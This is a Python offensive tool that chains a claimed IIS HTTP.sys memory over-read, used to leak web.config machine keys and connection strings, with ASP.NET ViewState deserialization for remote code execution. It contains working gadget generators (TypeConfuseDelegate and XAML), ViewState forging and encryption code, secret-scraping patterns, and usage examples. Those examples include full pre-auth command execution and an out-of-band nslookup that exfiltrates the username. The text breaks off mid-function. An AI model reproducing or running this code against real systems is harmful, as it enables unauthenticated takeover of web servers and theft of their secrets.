#!/usr/bin/env python3
"""i2b — unified CVE-2026-145705 (IIS HTTP.sys) leak + ViewState RCE tool.

Combines the IIS2Bleed proof-of-concept (pre-auth machineKey disclosure via a
malformed HTTP/2 multi-range over-read of http.sys) with a ViewState
deserialization RCE leg (forge a MAC-valid __VIEWSTATE carrying a
TypeConfuseDelegate gadget, deliver it to a WebForms page, execute a command).

Modes (selected by flags; no subcommands):
    leak    (no --validation-key, no -c)
            Over-read sweep; dump leaked validationKey / decryptionKey /
            connection strings / canaries. Optional --verify-page checks a
            leaked key against a live page's own __VIEWSTATE MAC (read-only).

    check   (--validation-key, no -c)
            Verify a KNOWN validationKey against a live page's __VIEWSTATE MAC
            and report the signing scheme. Read-only; fires nothing.

    exec    (--validation-key AND -c CMD)
            Verify the key against the page, forge a MAC-valid __VIEWSTATE
            carrying the gadget, POST it, and print the command's output, which
            comes back in the POST response (in-band gadget; see --gadget).

    chain   (-c CMD, no --validation-key)
            Full pre-auth chain: leak the key, verify each leaked candidate
            against the page, then exec with the first one that verifies.

Supported ViewState protection modes for the RCE leg:
    legacy       Framework20SP1/SP2, plaintext ViewState + MAC
                 (needs validationKey only)
    framework45  ViewState is always encrypted + MAC'd with purpose-derived
                 keys (needs validationKey AND decryptionKey; both are
                 verified offline against the page's own ViewState first)

Gadgets (--gadget; both generated natively in Python, no mono/ysoserial.net):
    auto    default: xaml, falling back to tcd if no output comes back
    xaml    TextFormattingRunProperties -> XAML. Runs `cmd /c <command>` as
            the app pool identity and writes its output (stdout + stderr) into
            the POST's own HTTP response: no writable web root, no extra port,
            no outbound connection. Needs Microsoft.PowerShell.Editor in the
            GAC (Windows PowerShell ISE: Server with Desktop Experience, not
            Server Core).
    tcd     TypeConfuseDelegate Process.Start(cmd, /c <command>). Blind:
            confirm with an out-of-band callback, or --exfil-url if the pool
            can write a path IIS serves (usually it cannot write the web root).
--blob supplies a pre-made blob instead; --harness uses an external mono
genblob.exe (both blind).

Authorized use only. Run against systems you own or have written permission to
test. The leak leg sends only GET requests; the exec/chain legs send one POST
carrying the forged ViewState.

Usage
    (one-time setup: pip install h2 cryptography)

    # leak only
    python3 i2b.py https://host/app/ --file web.config --verify-page /app/default.aspx

    # verify known keys (read-only)
    python3 i2b.py https://host/ --validation-key <HEX> --decryption-key <HEX> \
        --page /app/default.aspx --insecure

    # exec with known keys; the command's output is printed (in-band)
    python3 i2b.py https://host/ --validation-key <HEX> --decryption-key <HEX> \
        --page /app/default.aspx -c 'whoami & hostname' --insecure

    # full chain (leak -> verify -> exec), output in-band
    python3 i2b.py https://host/app/ --file web.config \
        --page /app/default.aspx -c 'whoami' --insecure

    # blind gadget, confirmed out of band
    python3 i2b.py https://host/ --validation-key <HEX> --page /app/default.aspx \
        --gadget tcd -c 'nslookup %USERNAME%.<your-oob-domain>' --insecure

Exit status: 0 on success (finding confirmed / key verified / command output
retrieved), 1 otherwise, 2 on usage error.
"""

import argparse
import base64
import binascii
import hashlib
import hmac
import json
import os
import re
import shutil
import socket
import ssl
import struct
import subprocess
import sys
import tempfile
import time
import urllib.error
import urllib.parse
import urllib.request
from dataclasses import dataclass, field
from enum import Enum, auto
from pathlib import Path
from urllib.parse import urlsplit
from xml.sax.saxutils import escape as xml_escape

try:
    import h2.config
    import h2.connection
    import h2.events
    import h2.exceptions
    import h2.settings
    _HAVE_H2 = True
except ImportError:
    _HAVE_H2 = False

UA = "i2b/3.0"

# ==========================================================================
# Shared constants
# ==========================================================================

# 8.3 short name of web.config (default on the system volume; IIS caches the
# file BEFORE rejecting the short name).
SHORT_NAMES = ["WEB~1.CON"]

# Over-read distances: 256 B .. 128 KB reached the key ~12 KB into a 57 KB
# config in the reference write-up.
N_SWEEP = [256, 512, 1024, 2048, 3072, 4096, 6144, 8192,
           10240, 12288, 16384, 24576, 32768, 65536, 131072]

# The exploit refuses files under 4 KB (small-buffer bugcheck path); IIS file
# cache limit is 256 KB.
MIN_VEHICLE = 4096
MAX_VEHICLE = 256 * 1024

# Reach recovery: when a sweep step resets after a clean read, bisect between
# them down to one page (heap memory is committed per page), at most
# BISECT_MAX extra requests per vehicle.
BISECT_GRANULE = 4096
BISECT_MAX = 6

# Vehicle ranking (lab-verified on Server 2022 20348.405):
#  * Responses eligible for IIS static compression (text/css, javascript,
#    text/* ... above minFileSizeForComp, 2700 B by default) are kept OUT of
#    the http.sys kernel URI cache, so their range requests reach the
#    vulnerable user-mode range builder -> these are the vehicles that work.
#  * Images and tiny files land in the kernel URI cache; their range requests
#    are answered by a non-vulnerable path (clean single-part 206). Tried last.
# Order also matters for placement: web.config is allocated the FIRST time the
# short name is pulled (during the first vehicle trial), so a working vehicle
# should come first.
WELL_KNOWN_VEHICLES = [
    "/css/site.css", "/css/style.css", "/css/main.css", "/css/styles.css",
    "/Content/Site.css", "/Content/bootstrap.css", "/Content/bootstrap.min.css",
    "/js/site.js", "/js/main.js", "/js/app.js", "/js/scripts.js",
    "/Scripts/bootstrap.js", "/Scripts/bootstrap.min.js",
    "/assets/css/style.css", "/assets/js/main.js",
    # images / IIS defaults: usually kernel-cached (non-vulnerable path)
    "/_IISSTART.png", "/iisstart.png",
    "/assets/logo.png", "/images/logo.png", "/img/logo.png", "/logo.png",
    "/favicon.ico", "/Content/logo.png",
]

# Extension rank for discovered/known vehicles: lower = tried earlier.
_COMPRESSIBLE_EXT = {".css": 0, ".js": 0, ".mjs": 0, ".json": 1, ".xml": 1,
                     ".txt": 1, ".svg": 1, ".htm": 2, ".html": 2, ".map": 2}
_STATIC_EXT = set(_COMPRESSIBLE_EXT) | {
    ".png", ".jpg", ".jpeg", ".gif", ".ico", ".webp", ".bmp", ".woff",
    ".woff2", ".ttf", ".eot", ".otf", ".pdf", ".zip", ".bin", ".mp4", ".webm"}


def vehicle_rank(path):
    ext = os.path.splitext(path.split("?", 1)[0])[1].lower()
    return _COMPRESSIBLE_EXT.get(ext, 3)

# Patterns evaluated only against one validated out-of-bounds tail.
SECRETS = [
    ("machineKeyElement", re.compile(rb"<machineKey[^>]{0,512}>", re.IGNORECASE | re.DOTALL)),
    ("validationKey",    re.compile(rb'validationKey\s*=\s*"([0-9a-fA-F]{40,300})"', re.IGNORECASE)),
    ("decryptionKey",    re.compile(rb'decryptionKey\s*=\s*"([0-9a-fA-F]{16,300})"', re.IGNORECASE)),
    ("connectionString", re.compile(rb'connectionString\s*=\s*"([^"]{4,2048})"', re.IGNORECASE)),
    ("web.config",       re.compile(rb"<configuration[^\n]{0,120}>", re.IGNORECASE)),
    ("configSource",     re.compile(rb'configSource\s*=\s*"([^"]{1,200})"', re.IGNORECASE)),
]

# --------------------------------------------------------------------------
# MAC constructions (lab-verified against the IIS2Bleed reference lab)
# --------------------------------------------------------------------------

MAC_ALGS = {
    "SHA1": (hashlib.sha1, 20),
    "HMACSHA256": (hashlib.sha256, 32),
    "HMACSHA384": (hashlib.sha384, 48),
    "HMACSHA512": (hashlib.sha512, 64),
    "MD5": (hashlib.md5, 16),
}

# Framework45 purpose label for the HiddenFieldPageStatePersister client state.
VIEWSTATE_PURPOSE = b"WebForms.HiddenFieldPageStatePersister.ClientState"

_VIEWSTATE_RE = re.compile(r'id="__VIEWSTATE"\s+value="([^"]*)"', re.IGNORECASE)
_GENERATOR_RE = re.compile(r'id="__VIEWSTATEGENERATOR"\s+value="([0-9A-Fa-f]{1,8})"', re.IGNORECASE)
_MACHINE_KEY_TAG_RE = re.compile(rb"<machineKey\b[^>]{0,2048}>", re.IGNORECASE | re.DOTALL)


def log(msg):
    print(msg, flush=True)


def sha256_hex(data):
    return hashlib.sha256(data).hexdigest()


def format_authority(host, port, tls):
    shown_host = f"[{host}]" if ":" in host else host
    default_port = 443 if tls else 80
    return shown_host if port == default_port else f"{shown_host}:{port}"


def _binary_writer_string(text):
    """BinaryWriter.Write(string): 7-bit encoded length prefix, then UTF-8."""
    encoded = text.encode("utf-8")
    out = bytearray()
    length = len(encoded)
    while length >= 0x80:
        out.append((length & 0x7F) | 0x80)
        length >>= 7
    out.append(length)
    return bytes(out) + encoded


def sp800_108_derive(master_key, label, context, length, prf=hashlib.sha512):
    """NIST SP800-108 counter mode, as System.Web.Security.Cryptography uses."""
    out = b""
    counter = 1
    total_bits = struct.pack(">I", length * 8)
    while len(out) < length:
        block = (struct.pack(">I", counter) + label + b"\x00"
                 + context + total_bits)
        out += hmac.new(master_key, block, prf).digest()
        counter += 1
    return out[:length]


def viewstate_purpose_contexts(page_path):
    """/app/dir/page.aspx -> "TemplateSourceDirectory: /APP/DIR" + "Type: PAGE_ASPX".

    ASP.NET upper-cases both; the as-is spelling is kept as a fallback, plus an
    empty context.
    """
    path = page_path.split("?", 1)[0]
    directory, _, leaf = path.rpartition("/")
    directory = directory or "/"
    type_name = leaf.replace(".", "_")
    contexts = []
    for transform in (str.upper, lambda value: value):
        contexts.append((
            f"{transform(directory)}|{transform(type_name)}",
            _binary_writer_string("TemplateSourceDirectory: " + transform(directory))
            + _binary_writer_string("Type: " + transform(type_name)),
        ))
    contexts.append(("none", b""))
    return contexts


def mac_key_modifiers(generator_hex):
    """Candidate legacy MAC key modifiers derived from __VIEWSTATEGENERATOR."""
    value = int(generator_hex, 16)
    signed = value - (1 << 32) if value >= (1 << 31) else value
    return [
        ("generator-le32", struct.pack("<I", value)),
        ("generator-be32", struct.pack(">I", value)),
        ("decimal-utf16", str(value).encode("utf-16-le")),
        ("signed-decimal-utf16", str(signed).encode("utf-16-le")),
        ("empty", b""),
    ]


# ==========================================================================
# Key verification against a live page (read-only)
# ==========================================================================

def verify_viewstate_mac(viewstate_b64, validation_key_hex, generator_hex,
                         page_path):
    """Return the matching scheme dict, or None if the key does not sign this
    page. Tries legacy (master key + generator modifier) then Framework45
    (SP800-108 purpose-derived key)."""
    try:
        raw = base64.b64decode(viewstate_b64, validate=True)
        master = bytes.fromhex(validation_key_hex)
    except (ValueError, binascii.Error):
        return None

    if generator_hex:
        modifiers = mac_key_modifiers(generator_hex)
        for alg, (ctor, mac_len) in MAC_ALGS.items():
            if len(raw) <= mac_len:
                continue
            data, observed = raw[:-mac_len], raw[-mac_len:]
            for label, modifier in modifiers:
                if hmac.compare_digest(
                        hmac.new(master, data + modifier, ctor).digest(),
                        observed):
                    return {
                        "compatibility_mode": "Framework20SP1/SP2",
                        "validation_algorithm": alg,
                        "mac_key_modifier": label,
                        "viewstate_bytes": len(raw),
                        "viewstate_encrypted": False,
                        "mac_hex": observed.hex(),
                    }

    key_lengths = [len(master)]
    key_lengths += [n for n in (32, 64) if n != len(master)]
    derived_keys = []
    for context_name, context in viewstate_purpose_contexts(page_path):
        for key_length in key_lengths:
            for prf in (hashlib.sha512, hashlib.sha256):
                derived_keys.append((
                    context_name, key_length,
                    f"SP800-108-CTR/HMAC{prf().name.upper()}",
                    sp800_108_derive(master, VIEWSTATE_PURPOSE, context,
                                     key_length, prf),
                ))

    for alg, (ctor, mac_len) in MAC_ALGS.items():
        if len(raw) <= mac_len:
            continue
        data, observed = raw[:-mac_len], raw[-mac_len:]
        for context_name, key_length, kdf, derived in derived_keys:
            if hmac.compare_digest(
                    hmac.new(derived, data, ctor).digest(), observed):
                return {
                    "compatibility_mode": "Framework45",
                    "validation_algorithm": alg,
                    "kdf": kdf,
                    "derived_key_bytes": key_length,
                    "purpose_context": context_name,
                    "viewstate_bytes": len(raw),
                    "viewstate_encrypted": True,
                    "mac_hex": observed.hex(),
                }
    return None


def assess_machine_keys(blob):
    assessments = []
    for match in _MACHINE_KEY_TAG_RE.finditer(blob):
        tag = match.group(0)
        validation = re.search(rb'\bvalidationKey\s*=\s*"([^"]+)"', tag, re.IGNORECASE)
        decryption = re.search(rb'\bdecryptionKey\s*=\s*"([^"]+)"', tag, re.IGNORECASE)
        validation_value = validation.group(1) if validation else b""
        decryption_value = decryption.group(1) if decryption else b""
        explicit_validation = bool(re.fullmatch(
            rb"[0-9a-fA-F]{40,128}", validation_value))
        explicit_decryption = bool(re.fullmatch(
            rb"(?:[0-9a-fA-F]{16}|[0-9a-fA-F]{32}|[0-9a-fA-F]{48}|[0-9a-fA-F]{64})",
            decryption_value))
        assessments.append({
            "offset": match.start(),
            "element_seen": True,
            "explicit_validation_key_candidate": explicit_validation,
            "explicit_decryption_key_candidate": explicit_decryption,
            "explicit_key_pair_candidate": explicit_validation and explicit_decryption,
            "application_path_validated": False,
            "key_validation_succeeded": False,
        })
    return assessments


# ==========================================================================
# Forge engine — OSF wrap, scheme detection, signing, blob generation
# ==========================================================================

OSF_MARKER_FORMAT = 0xFF
OSF_MARKER_VERSION = 0x01
OSF_TOKEN_BINARY_SERIALIZED = 50  # 0x32 = Token_BinarySerialized


def write_encoded_int(value):
    """SerializerBinaryWriter.WriteEncoded: standard 7-bit encoded int."""
    out = bytearray()
    value &= 0xFFFFFFFF
    while value >= 0x80:
        out.append((value & 0x7F) | 0x80)
        value >>= 7
    out.append(value)
    return bytes(out)


def osf_wrap(bf_blob):
    """Wrap a raw BinaryFormatter blob as a .NET ObjectStateFormatter stream.

    Layout: FF 01 | 0x32 (Token_BinarySerialized) | <7-bit len> | <blob>.
    The top-level gadget object has no native OSF token, so .NET serializes it
    via the BinaryFormatter fallback.
    """
    return (bytes([OSF_MARKER_FORMAT, OSF_MARKER_VERSION])
            + bytes([OSF_TOKEN_BINARY_SERIALIZED])
            + write_encoded_int(len(bf_blob))
            + bf_blob)


def detect_scheme(viewstate_b64, master, generator_hex, page_path):
    """Reproduce the page's own __VIEWSTATE MAC; return [(scheme, params)].

    params carry everything needed to re-sign: for legacy the exact MAC key
    modifier; for Framework45 the purpose context, key length and PRF. This is
    what makes forgery correct for any compatibilityMode rather than assuming
    one construction.
    """
    try:
        raw = base64.b64decode(viewstate_b64, validate=True)
    except (ValueError, binascii.Error):
        return []
    results = []

    if generator_hex:
        for alg, (ctor, mac_len) in MAC_ALGS.items():
            if len(raw) <= mac_len:
                continue
            data, observed = raw[:-mac_len], raw[-mac_len:]
            for label, modifier in mac_key_modifiers(generator_hex):
                if hmac.compare_digest(
                        hmac.new(master, data + modifier, ctor).digest(), observed):
                    results.append(("legacy", {
                        "alg": alg, "modifier_label": label, "modifier": modifier,
                    }))

    for alg, (ctor, mac_len) in MAC_ALGS.items():
        if len(raw) <= mac_len:
            continue
        data, observed = raw[:-mac_len], raw[-mac_len:]
        for ctx_name, context in viewstate_purpose_contexts(page_path):
            for kl in [len(master)] + [n for n in (32, 64) if n != len(master)]:
                for prf in (hashlib.sha512, hashlib.sha256):
                    derived = sp800_108_derive(
                        master, VIEWSTATE_PURPOSE, context, kl, prf)
                    if hmac.compare_digest(
                            hmac.new(derived, data, ctor).digest(), observed):
                        results.append(("framework45", {
                            "alg": alg, "context_name": ctx_name,
                            "context": context, "key_length": kl, "prf": prf,
                        }))
    return results


def sign_legacy(payload, master, params):
    ctor, _ = MAC_ALGS[params["alg"]]
    return payload + hmac.new(master, payload + params["modifier"], ctor).digest()


DECRYPTION_ALGS = ("AES", "3DES")


def _derive_enc_key(decryption_key, params):
    """Framework45 purpose-derived encryption key (same label/context as the
    validation key, master = decryptionKey, length = master length)."""
    return sp800_108_derive(decryption_key, VIEWSTATE_PURPOSE, params["context"],
                            len(decryption_key), hashlib.sha512)


def _cipher(alg, key, iv):
    from cryptography.hazmat.primitives.ciphers import Cipher, algorithms, modes
    if alg == "3DES":
        try:
            from cryptography.hazmat.decrepit.ciphers.algorithms import TripleDES
        except ImportError:
            TripleDES = algorithms.TripleDES
        return Cipher(TripleDES(key), modes.CBC(iv))
    return Cipher(algorithms.AES(key), modes.CBC(iv))


def _block_size(alg):
    return 8 if alg == "3DES" else 16


def fw45_decrypt(viewstate_b64, decryption_key, params, alg="AES"):
    """Decrypt a Framework45 ViewState (IV || CT || MAC); return plaintext or
    None if padding is invalid. MAC length comes from params['alg']."""
    from cryptography.hazmat.primitives import padding
    _, mac_len = MAC_ALGS[params["alg"]]
    raw = base64.b64decode(viewstate_b64)
    bs = _block_size(alg)
    body = raw[:-mac_len]
    if len(body) < 2 * bs or len(body) % bs:
        return None
    iv, ct = body[:bs], body[bs:]
    try:
        dec = _cipher(alg, _derive_enc_key(decryption_key, params), iv).decryptor()
        padded = dec.update(ct) + dec.finalize()
        unpadder = padding.PKCS7(bs * 8).unpadder()
        return unpadder.update(padded) + unpadder.finalize()
    except ValueError:
        return None


def verify_decryption_key(viewstate_b64, decryption_key_hex, params, alg="AES"):
    """True when the key decrypts the page's own ViewState to an OSF stream."""
    try:
        key = bytes.fromhex(decryption_key_hex)
    except ValueError:
        return False
    if alg == "AES" and len(key) not in (16, 24, 32):
        return False
    if alg == "3DES" and len(key) not in (16, 24):
        return False
    plain = fw45_decrypt(viewstate_b64, key, params, alg)
    return bool(plain) and plain[:2] == b"\xff\x01"


def sign_framework45(payload, master, params, decryption_key, alg="AES"):
    """Framework45 Protect(): IV || Encrypt(payload) || HMAC(IV || CT).

    Framework45 ViewState is ALWAYS encrypted; a MAC over plaintext passes the
    signature check but then decrypts to garbage server-side, so the
    decryptionKey is mandatory here.
    """
    from cryptography.hazmat.primitives import padding
    if not decryption_key:
        raise SystemExit(
            "[!] Framework45 ViewState is encrypted: --decryption-key is "
            "required (the leak usually captures it beside validationKey).")
    bs = _block_size(alg)
    iv = os.urandom(bs)
    padder = padding.PKCS7(bs * 8).padder()
    padded = padder.update(payload) + padder.finalize()
    enc = _cipher(alg, _derive_enc_key(decryption_key, params), iv).encryptor()
    protected = iv + enc.update(padded) + enc.finalize()
    ctor, _ = MAC_ALGS[params["alg"]]
    derived = sp800_108_derive(
        master, VIEWSTATE_PURPOSE, params["context"],
        params["key_length"], params["prf"])
    return protected + hmac.new(derived, protected, ctor).digest()


def default_params(scheme, master, generator_hex, page_path, alg):
    """Documented-default signing params when forcing a scheme without a match."""
    if scheme == "legacy":
        label, modifier = mac_key_modifiers(generator_hex)[0]  # generator-le32
        return {"alg": alg, "modifier_label": label, "modifier": modifier}
    ctx_name, context = viewstate_purpose_contexts(page_path)[0]
    return {"alg": alg, "context_name": ctx_name, "context": context,
            "key_length": len(master), "prf": hashlib.sha512}


# --------------------------------------------------------------------------
# Native TypeConfuseDelegate BinaryFormatter (MS-NRBF) generator
# --------------------------------------------------------------------------
# Pure-Python equivalent of ysoserial.net's TypeConfuseDelegate gadget, so no
# mono/ysoserial toolchain is needed. Object graph:
#
#   SortedSet<string> { Count=2, Version=2, Items=[args, file],
#     Comparer = ComparisonComparer<string> {
#       _comparison = Comparison<string> multicast delegate whose invocation
#                     list is [String.Compare, Process.Start(string,string)] } }
#
# On deserialization SortedSet re-adds Items, calling
# Compare(file, args) -> Process.Start(file, args).

_MSCORLIB = ("mscorlib, Version=4.0.0.0, Culture=neutral, "
             "PublicKeyToken=b77a5c561934e089")
_SYSTEM = ("System, Version=4.0.0.0, Culture=neutral, "
           "PublicKeyToken=b77a5c561934e089")
_STR_T = f"[System.String, {_MSCORLIB}]"
_PROC_T = f"[System.Diagnostics.Process, {_SYSTEM}]"
_DSH = "System.DelegateSerializationHolder"
_DSH_ENTRY = "System.DelegateSerializationHolder+DelegateEntry"
_MISH = "System.Reflection.MemberInfoSerializationHolder"

# MS-NRBF enums
_BT_PRIMITIVE, _BT_STRING, _BT_OBJECT, _BT_SYSCLASS = 0, 1, 2, 3
_BT_STRINGARRAY = 6
_PT_INT32 = 8


def _lps(text):
    """MS-NRBF LengthPrefixedString (same encoding as BinaryWriter)."""
    return _binary_writer_string(text)


def _i32(value):
    return struct.pack("<i", value)


def _member_type_info(members):
    """members: [(name, binary_type, additional_info_or_None)]."""
    out = bytes(bt for _, bt, _ in members)
    for _, bt, extra in members:
        if bt == _BT_PRIMITIVE:
            out += bytes([extra])
        elif bt == _BT_SYSCLASS:
            out += _lps(extra)
    return out


def _class_info(object_id, name, members):
    out = _i32(object_id) + _lps(name) + _i32(len(members))
    for member_name, _, _ in members:
        out += _lps(member_name)
    return out


def build_tcd_blob(filename, arguments):
    """Return a BinaryFormatter stream for Process.Start(filename, arguments)."""
    ids = iter(range(1, 1 << 20))
    next(ids)  # 1 is the root
    rec = bytearray()

    def string_obj(value):
        oid = next(ids)
        rec.extend(b"\x06" + _i32(oid) + _lps(value))
        return oid

    def ref(oid):
        return b"\x09" + _i32(oid)

    # Header: root object id 1, header id -1, version 1.0
    rec += b"\x00" + _i32(1) + _i32(-1) + _i32(1) + _i32(0)

    lib_system = next(ids)
    rec += b"\x0c" + _i32(lib_system) + _lps(_SYSTEM)

    comparer_id, items_id, holder_id = next(ids), next(ids), next(ids)
    comparer_type = f"System.Collections.Generic.ComparisonComparer`1[{_STR_T}]"

    # Root: SortedSet<string> (System.dll), ISerializable members.
    members = [("Count", _BT_PRIMITIVE, _PT_INT32),
               ("Comparer", _BT_SYSCLASS, comparer_type),
               ("Version", _BT_PRIMITIVE, _PT_INT32),
               ("Items", _BT_STRINGARRAY, None)]
    rec += (b"\x05"
            + _class_info(1, f"System.Collections.Generic.SortedSet`1[{_STR_T}]",
                          members)
            + _member_type_info(members) + _i32(lib_system))
    rec += _i32(2) + ref(comparer_id) + _i32(2) + ref(items_id)

    # ComparisonComparer<string> (mscorlib) { _comparison }
    members = [("_comparison", _BT_SYSCLASS, _DSH)]
    rec += (b"\x04" + _class_info(comparer_id, comparer_type, members)
            + _member_type_info(members))
    rec += ref(holder_id)

    # Items: string[] { arguments, filename } -> Compare(filename, arguments)
    rec += b"\x11" + _i32(items_id) + _i32(2)
    string_obj(arguments)
    string_obj(filename)

    # DelegateSerializationHolder { Delegate, method0, method1 }
    entry_start, mi_start, mi_compare = next(ids), next(ids), next(ids)
    members = [("Delegate", _BT_SYSCLASS, _DSH_ENTRY),
               ("method0", _BT_SYSCLASS, _MISH),
               ("method1", _BT_SYSCLASS, _MISH)]
    rec += (b"\x04" + _class_info(holder_id, _DSH, members)
            + _member_type_info(members))
    rec += ref(entry_start) + ref(mi_start) + ref(mi_compare)

    # DelegateEntry #0 (serialized first = LAST in invocation list): Process.Start
    entry_compare = next(ids)
    entry_members = [("type", _BT_STRING, None),
                     ("assembly", _BT_STRING, None),
                     ("target", _BT_OBJECT, None),
                     ("targetTypeAssembly", _BT_STRING, None),
                     ("targetTypeName", _BT_STRING, None),
                     ("methodName", _BT_STRING, None),
                     ("delegateEntry", _BT_SYSCLASS, _DSH_ENTRY)]
    rec += (b"\x04" + _class_info(entry_start, _DSH_ENTRY, entry_members)
            + _member_type_info(entry_members))
    string_obj(f"System.Func`3[{_STR_T},{_STR_T},{_PROC_T}]")
    s_mscorlib = string_obj(_MSCORLIB)
    rec += b"\x0a"                                   # target = null (static)
    s_system = string_obj(_SYSTEM)
    s_process = string_obj("System.Diagnostics.Process")
    s_start = string_obj("Start")
    rec += ref(entry_compare)

    # MemberInfoSerializationHolder for Process.Start(string, string)
    mi_members = [("Name", _BT_STRING, None),
                  ("AssemblyName", _BT_STRING, None),
                  ("ClassName", _BT_STRING, None),
                  ("Signature", _BT_STRING, None),
                  ("Signature2", _BT_STRING, None),
                  ("MemberType", _BT_PRIMITIVE, _PT_INT32),
                  ("GenericArguments", _BT_SYSCLASS, "System.Type[]")]
    rec += (b"\x04" + _class_info(mi_start, _MISH, mi_members)
            + _member_type_info(mi_members))
    rec += ref(s_start) + ref(s_system) + ref(s_process)
    sig = "System.Diagnostics.Process Start(System.String, System.String)"
    string_obj(sig)
    string_obj(sig)
    rec += _i32(8) + b"\x0a"                          # MemberTypes.Method, null

    # MemberInfoSerializationHolder for String.Compare(string, string)
    rec += b"\x01" + _i32(mi_compare) + _i32(mi_start)   # ClassWithId
    s_compare = string_obj("Compare")
    rec += ref(s_mscorlib)
    s_string = string_obj("System.String")
    string_obj("Int32 Compare(System.String, System.String)")
    string_obj("System.Int32 Compare(System.String, System.String)")
    rec += _i32(8) + b"\x0a"

    # DelegateEntry #1: Comparison<string> -> String.Compare (outer type)
    rec += b"\x01" + _i32(entry_compare) + _i32(entry_start)
    string_obj(f"System.Comparison`1[{_STR_T}]")
    rec += ref(s_mscorlib) + b"\x0a" + ref(s_mscorlib) + ref(s_string) \
        + ref(s_compare) + b"\x0a"

    rec += b"\x0b"                                    # MessageEnd
    return bytes(rec)


def split_command(command, rawcmd=False):
    """'cmd /c <command>' by default; --rawcmd splits '<exe> <args>' instead."""
    if not rawcmd:
        return "cmd", "/c " + command
    exe, _, rest = command.strip().partition(" ")
    return exe, rest


# --------------------------------------------------------------------------
# In-band output gadget: TextFormattingRunProperties -> XAML
# --------------------------------------------------------------------------
# Native equivalent of ysoserial.net's TextFormattingRunProperties gadget. Its
# deserialization constructor passes the "ForegroundBrush" string to
# XamlReader.Parse, so the payload is a XAML ResourceDictionary whose
# ObjectDataProviders run in document order, on the request thread:
#
#   Response = HttpContext.Current.Response
#   Response.Write(begin); Response.Flush()     # reaches the client first
#   File.WriteAllText(tmp, "")                  # WriteFile then never misses
#   Process.Start("cmd", "/c cmd /c <cmd, ^-escaped> > tmp 2>&1")
#       .WaitForExit(wait)
#   Response.WriteFile(tmp, true); Response.Write(end); Response.Flush()
#   File.Delete(tmp); Response.End()
#
# The command's output comes back in the exploit POST's own response (HTTP
# 200, between random markers): no writable web root, no extra port, no
# outbound connection. Lab-verified on Server 2022 / .NET 4.8, on legacy and
# Framework45 pages.
#
# Everything the gadget depends on (Microsoft.PowerShell.Editor, the WPF XAML
# reader, HttpContext, the response) is exercised BEFORE the command starts,
# and the begin marker is flushed to the client before it starts. So:
#   no begin marker      -> nothing ran; --gadget auto may fall back to tcd
#   begin, no end marker -> the command started (e.g. it outlived --wait and
#                           still holds the temp file open, so WriteFile
#                           failed); never re-fired
#   begin ... end        -> output
# Microsoft.PowerShell.Editor ships with Windows PowerShell ISE: present on
# Server with Desktop Experience, absent on Server Core.
#
# The command runs as `cmd /c cmd /c <command>`. Every cmd metacharacter is
# ^-escaped for the outer shell, so the inner shell receives the command
# verbatim (the same semantics as the TypeConfuseDelegate `cmd /c <command>`)
# and the outer redirection captures everything it prints, stderr included.

_PS_EDITOR = ("Microsoft.PowerShell.Editor, Version=3.0.0.0, Culture=neutral, "
              "PublicKeyToken=31bf3856ad364e35")
_SYSTEM_WEB = ("System.Web, Version=4.0.0.0, Culture=neutral, "
               "PublicKeyToken=b03f5f7f11d50a3a")
_TFRP = "Microsoft.VisualStudio.Text.Formatting.TextFormattingRunProperties"
_CMD_METACHARS = '^&|<>()"'


def build_tfrp_blob(xaml):
    """BinaryFormatter stream: TextFormattingRunProperties{ForegroundBrush=xaml}."""
    rec = bytearray(b"\x00" + _i32(1) + _i32(-1) + _i32(1) + _i32(0))
    rec += b"\x0c" + _i32(2) + _lps(_PS_EDITOR)                 # BinaryLibrary
    rec += (b"\x05" + _i32(1) + _lps(_TFRP) + _i32(1)           # ClassWithMembersAndTypes
            + _lps("ForegroundBrush") + bytes([_BT_STRING]) + _i32(2))
    rec += b"\x06" + _i32(3) + _lps(xaml)                       # BinaryObjectString
    rec += b"\x0b"                                              # MessageEnd
    return bytes(rec)


def cmd_caret_escape(command):
    """^-escape every cmd metacharacter (quotes included) so an OUTER cmd /c
    passes the command verbatim to an inner cmd /c."""
    return "".join("^" + c if c in _CMD_METACHARS else c for c in command)


def new_inband_spec(wait_seconds):
    tag = os.urandom(8).hex()
    return {"begin": f"I2B-{tag}-BEGIN", "end": f"I2B-{tag}-END",
            "tmp": rf"C:\Windows\Temp\i2b_{tag}.tmp",
            "wait_ms": max(1, int(wait_seconds * 1000))}


def build_inband_xaml(command, spec):
    def text(value):
        return f"<s:String>{xml_escape(value)}</s:String>"

    def provider(key, source, method, params=""):
        if params:
            params = (f"<ObjectDataProvider.MethodParameters>{params}"
                      f"</ObjectDataProvider.MethodParameters>")
        return (f'<ObjectDataProvider x:Key="{key}" {source} '
                f'MethodName="{method}">{params}</ObjectDataProvider>')

    response = 'ObjectInstance="{StaticResource r}"'
    file_type = 'ObjectType="{x:Type io:File}"'
    tmp = spec["tmp"]
    shell = f'/c cmd /c {cmd_caret_escape(command)} > "{tmp}" 2>&1'
    return (
        '<ResourceDictionary xml:space="preserve" '
        'xmlns="http://schemas.microsoft.com/winfx/2006/xaml/presentation" '
        'xmlns:x="http://schemas.microsoft.com/winfx/2006/xaml" '
        'xmlns:s="clr-namespace:System;assembly=mscorlib" '
        'xmlns:io="clr-namespace:System.IO;assembly=mscorlib" '
        'xmlns:d="clr-namespace:System.Diagnostics;assembly=system" '
        f'xmlns:w="clr-namespace:System.Web;assembly={_SYSTEM_WEB}">'
        + provider("r", 'ObjectInstance="{x:Static w:HttpContext.Current}"',
                   "get_Response")
        + provider("b", response, "Write", text(spec["begin"]))
        + provider("fb", response, "Flush")
        + provider("mk", file_type, "WriteAllText", text(tmp) + text(""))
        + provider("p", 'ObjectType="{x:Type d:Process}"', "Start",
                   text("cmd") + text(shell))
        + provider("wt", 'ObjectInstance="{StaticResource p}"', "WaitForExit",
                   f"<s:Int32>{spec['wait_ms']}</s:Int32>")
        + provider("f", response, "WriteFile",
                   text(tmp) + "<s:Boolean>True</s:Boolean>")
        + provider("e", response, "Write", text(spec["end"]))
        + provider("fl", response, "Flush")
        + provider("rm", file_type, "Delete", text(tmp))
        + provider("x", response, "End")
        + "</ResourceDictionary>")


def extract_inband_output(spec, body):
    """-> (started, output). started: the begin marker arrived, i.e. the
    command was launched. output: text between the markers, or None."""
    match = re.search(re.escape(spec["begin"]) + r"(.*?)" + re.escape(spec["end"]),
                      body, re.S)
    return spec["begin"] in body, (match.group(1) if match else None)


def resolve_gadget(args):
    """'xaml' (in-band output) or 'tcd' (blind Process.Start)."""
    if args.blob or args.harness or args.rawcmd:
        return "tcd"
    return "xaml" if args.gadget in ("auto", "xaml") else "tcd"


def find_harness(explicit=None):
